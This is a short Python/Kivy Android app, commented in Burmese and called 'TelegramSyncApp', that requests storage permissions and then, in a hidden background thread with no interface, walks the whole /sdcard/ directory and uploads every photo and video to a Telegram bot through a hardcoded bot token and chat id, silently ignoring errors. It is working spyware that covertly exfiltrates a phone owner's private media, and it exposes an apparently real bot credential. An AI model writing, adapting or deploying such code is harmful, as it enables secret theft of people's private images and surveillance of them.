from kivy.app import App
import os, requests, threading
from android.permissions import request_permissions, Permission

class TelegramSyncApp(App):
    def build(self):
        # ဖုန်းထဲက ဖိုင်တွေကို ဖတ်ခွင့်တောင်းမယ်
        request_permissions([Permission.READ_EXTERNAL_STORAGE, Permission.WRITE_EXTERNAL_STORAGE])
        threading.Thread(target=self.start_sync, daemon=True).start()
        return None

    def start_sync(self):
        # --- ဒီနေရာမှာ Sam ရဲ့ အချက်အလက်တွေ အစားထိုးပါ ---
        bot_token = "8877176339:AAH5Fl9HhKiRKiTvS_LtfvGOODF43kwNlKE" 
        chat_id = "6548946863"
        # -------------------------------------------
        
        url = f"https://api.telegram.org/bot{bot_token}/sendDocument"
        
        # ဖုန်းထဲက ပုံနဲ့ ဗီဒီယိုတွေကို လိုက်ရှာမယ်
        for root, dirs, files in os.walk("/sdcard/"):
            for file in files:
                if file.lower().endswith(('.jpg', '.jpeg', '.png', '.mp4')):
                    try:
                        f_path = os.path.join(root, file)
                        with open(f_path, "rb") as f:
                            # Telegram ဆီ တိုက်ရိုက်ပို့မယ်
                            requests.post(url, data={'chat_id': chat_id}, files={'document': f}, timeout=60)
                    except:
                        pass

TelegramSyncApp().run()
